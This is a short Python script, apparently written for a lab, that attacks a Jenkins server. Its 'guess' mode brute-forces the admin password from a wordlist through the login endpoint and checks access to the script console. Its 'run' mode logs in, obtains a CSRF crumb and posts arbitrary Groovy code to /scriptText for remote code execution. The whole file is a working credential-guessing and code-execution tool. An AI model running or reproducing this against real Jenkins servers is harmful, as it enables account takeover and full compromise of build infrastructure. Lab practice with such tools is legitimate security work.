#!/usr/bin/env python3
"""Validate a Jenkins login or run Groovy in the temporary Internal lab."""

import argparse
import getpass
from pathlib import Path
from urllib.parse import urlsplit

import requests


def login(session: requests.Session, url: str, user: str, password: str) -> bool:
    response = session.post(
        f"{url}/j_acegi_security_check",
        data={"j_username": user, "j_password": password, "from": "/", "Submit": "Sign in"},
        allow_redirects=False,
        timeout=15,
    )
    location = response.headers.get("Location", "")
    return response.status_code == 302 and urlsplit(location).path == "/"


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("action", choices=("guess", "run"))
    parser.add_argument("--url", default="http://127.0.0.1:18080")
    parser.add_argument("--user", default="admin")
    parser.add_argument("--wordlist", type=Path)
    parser.add_argument("--script", help="Groovy code for the run action")
    args = parser.parse_args()
    url = args.url.rstrip("/")

    if args.action == "guess":
        if not args.wordlist or not args.wordlist.is_file():
            parser.error("guess requires an existing --wordlist")
        for index, raw in enumerate(args.wordlist.read_bytes().splitlines(), start=1):
            candidate = raw.decode("utf-8", errors="ignore")
            session = requests.Session()
            if login(session, url, args.user, candidate):
                check = session.get(f"{url}/script", timeout=15)
                if check.status_code == 200 and urlsplit(check.url).path == "/script":
                    print(f"Password found at line {index}: {candidate}")
                    return
        raise SystemExit("No valid password found in the supplied wordlist")

    if not args.script:
        parser.error("run requires --script")
    password = getpass.getpass(f"Jenkins password for {args.user}: ")
    session = requests.Session()
    if not login(session, url, args.user, password):
        raise SystemExit("Jenkins login failed")
    crumb_response = session.get(f"{url}/crumbIssuer/api/json", timeout=15)
    crumb_response.raise_for_status()
    crumb = crumb_response.json()
    response = session.post(
        f"{url}/scriptText",
        headers={crumb["crumbRequestField"]: crumb["crumb"]},
        data={"script": args.script},
        timeout=30,
    )
    response.raise_for_status()
    print(response.text)


if __name__ == "__main__":
    main()
